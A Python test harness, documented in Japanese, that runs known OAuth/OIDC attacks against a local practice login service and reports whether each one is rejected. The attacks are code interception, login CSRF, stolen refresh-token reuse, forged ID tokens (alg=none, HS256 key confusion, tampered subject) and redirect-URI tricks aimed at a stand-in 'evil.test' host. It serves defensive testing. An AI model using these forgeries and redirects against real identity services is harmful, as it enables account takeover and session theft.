"""練習用のログインのサービスに、よく知られた攻撃を試す。あなたの oauthclient.py と idtoken.py を使う。
自分のコンピュータの中の、練習用のサービスにだけ使うこと。

    python3 tools/attack.py 9000 intercept|csrf|refresh|forge|redirect

  intercept  戻ってきた code を、ほかのアプリが盗んで、トークンに換えようとする
  csrf       攻撃者が自分のアカウントの code を、被害者のアプリに渡す（ログインのすり替え）
  refresh    盗んだリフレッシュトークンを、攻撃者が使う
  forge      にせの ID トークン（alg=none、HS256、書きかえ、ほかのアプリ用など）を、アプリに渡す
  redirect   登録と少し違う戻り先で、code を受け取ろうとする

結果を1行の JSON で出す。
"""

import base64
import hashlib
import hmac
import json
import secrets
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import idtoken  # noqa: E402
import oauthclient as oc  # noqa: E402
from flow import CLIENT, REDIRECT, get, post  # noqa: E402


def conf(iss):
    return json.loads(get(iss + "/.well-known/openid-configuration")[2])


def start(c, user, pkce=True, client=CLIENT, redirect=REDIRECT):
    v, st, nonce = oc.make_verifier(), secrets.token_urlsafe(12), secrets.token_urlsafe(12)
    url = oc.authorize_url(c["authorization_endpoint"], client, redirect, "openid", st, nonce, oc.challenge(v))
    if not pkce:
        url = url.split("&code_challenge=")[0]
    status, hd, body = get(url + "&user=" + user)
    return {"verifier": v, "state": st, "nonce": nonce, "status": status, "location": hd.get("Location"), "body": body}


def naive_code(url):
    from urllib.parse import parse_qs, urlparse
    return parse_qs(urlparse(url).query).get("code", [None])[0]


def intercept(iss):
    c = conf(iss)
    out = {}
    for pkce in (True, False):
        f = start(c, "alice", pkce=pkce)
        if not f["location"] or "code=" not in f["location"]:
            out["pkce" if pkce else "no_pkce"] = {"authorize": f["location"] or f["status"]}
            continue
        code = naive_code(f["location"])
        s1, r1 = post(c["token_endpoint"], {"grant_type": "authorization_code", "code": code,
                                             "redirect_uri": REDIRECT, "client_id": CLIENT,
                                             "code_verifier": oc.make_verifier()})
        s2, r2 = post(c["token_endpoint"], oc.token_request(code, REDIRECT, CLIENT, f["verifier"]))
        out["pkce" if pkce else "no_pkce"] = {"attacker": [s1, r1.get("error"), "access_token" in r1],
                                              "victim_after": [s2, r2.get("error")]}
    return out


def csrf(iss):
    c = conf(iss)
    out = {}
    for pkce in (True, False):
        m = start(c, "mallory", pkce=pkce)          # 攻撃者が自分でログインし、戻り先の URL で止める
        victim = start(c, "alice", pkce=pkce)       # 被害者のアプリが始めた（state と verifier を持っている）
        stolen_url = m["location"]
        code = naive_code(stolen_url)
        s, r = post(c["token_endpoint"], {"grant_type": "authorization_code", "code": code, "redirect_uri": REDIRECT,
                                          "client_id": CLIENT, **({"code_verifier": victim["verifier"]} if pkce else {})})
        naive = r.get("id_token") and idtoken.decode(r["id_token"])[1]["sub"]
        try:
            oc.parse_callback(stolen_url, victim["state"])
            checked = "accepted"
        except (ValueError, PermissionError) as e:
            checked = "rejected: " + str(e)
        out["pkce" if pkce else "no_pkce"] = {"naive_app_logged_in_as": naive or f"{s} {r.get('error')}",
                                              "state_check": checked}
    return out


def refresh(iss):
    c = conf(iss)
    f = start(c, "alice")
    s, tok = post(c["token_endpoint"], oc.token_request(naive_code(f["location"]), REDIRECT, CLIENT, f["verifier"]))
    stolen = tok["refresh_token"]
    steps = []
    s, new = post(c["token_endpoint"], oc.refresh_request(stolen, CLIENT))
    steps.append(["victim refresh", s])
    s, r = post(c["token_endpoint"], oc.refresh_request(stolen, CLIENT))
    steps.append(["attacker uses stolen", s, r.get("error")])
    if "refresh_token" in new:
        s, r = post(c["token_endpoint"], oc.refresh_request(new["refresh_token"], CLIENT))
        steps.append(["victim refresh again", s, r.get("error")])
        s, _, _ = get(c["userinfo_endpoint"], {"Authorization": "Bearer " + new["access_token"]})
        steps.append(["victim userinfo", s])
    ok = 0
    for _ in range(20):
        s, r = post(c["token_endpoint"], oc.refresh_request(stolen, CLIENT))
        ok += s == 200
    steps.append(["attacker 20 more tries ok", ok])
    return steps


def b64(d):
    return base64.urlsafe_b64encode(d if isinstance(d, bytes) else json.dumps(d, separators=(",", ":")).encode()).decode().rstrip("=")


def forge(iss):
    c = conf(iss)
    keys = json.loads(get(c["jwks_uri"])[2])
    f = start(c, "alice")
    s, tok = post(c["token_endpoint"], oc.token_request(naive_code(f["location"]), REDIRECT, CLIENT, f["verifier"]))
    good = tok["id_token"]
    h, cl, _, sig = idtoken.decode(good)
    other = start(c, "bob", client="other-app", redirect="http://127.0.0.1:8002/cb")
    s, otok = post(c["token_endpoint"], oc.token_request(naive_code(other["location"]), "http://127.0.0.1:8002/cb",
                                                       "other-app", other["verifier"]))
    pub = json.dumps(keys["keys"][0]).encode()
    evil = dict(cl, sub="mallory")
    hs_input = b64({"alg": "HS256", "typ": "JWT"}) + "." + b64(evil)
    cases = {
        "valid": (good, f["nonce"], time.time()),
        "alg_none": (b64({"alg": "none", "typ": "JWT"}) + "." + b64(evil) + ".", f["nonce"], time.time()),
        "hs256_with_public_key": (hs_input + "." + b64(hmac.new(pub, hs_input.encode(), hashlib.sha256).digest()),
                                  f["nonce"], time.time()),
        "tampered_sub": (good.split(".")[0] + "." + b64(evil) + "." + good.split(".")[2], f["nonce"], time.time()),
        "other_app_token": (otok["id_token"], other["nonce"], time.time()),
        "replayed_nonce": (good, "another-login-nonce", time.time()),
        "expired": (good, f["nonce"], cl["exp"] + 120),
    }
    out = {}
    for name, (t, nonce, now) in cases.items():
        naive = json.loads(idtoken.b64url_decode(t.split(".")[1])).get("sub")
        try:
            v = idtoken.verify(t, keys, iss, CLIENT, nonce, now)["sub"]
        except idtoken.InvalidToken as e:
            v = "rejected: " + str(e)
        out[name] = {"naive_decode_sub": naive, "verify": v}
    return out


def redirect(iss):
    c = conf(iss)
    out = {}
    for ru in (REDIRECT, "http://127.0.0.1:8001/callback/../steal", "http://127.0.0.1:8001.evil.test/steal",
               "http://127.0.0.1:8001/callbackX"):
        f = start(c, "alice", redirect=ru)
        out[ru] = f["status"] if f["status"] != 302 else "302 → " + f["location"].split("?")[0]
    return out


def main(port, what):
    iss = f"http://127.0.0.1:{port}"
    print(json.dumps({"attack": what, "result": globals()[what](iss)}, ensure_ascii=False))


if __name__ == "__main__":
    main(*sys.argv[1:])
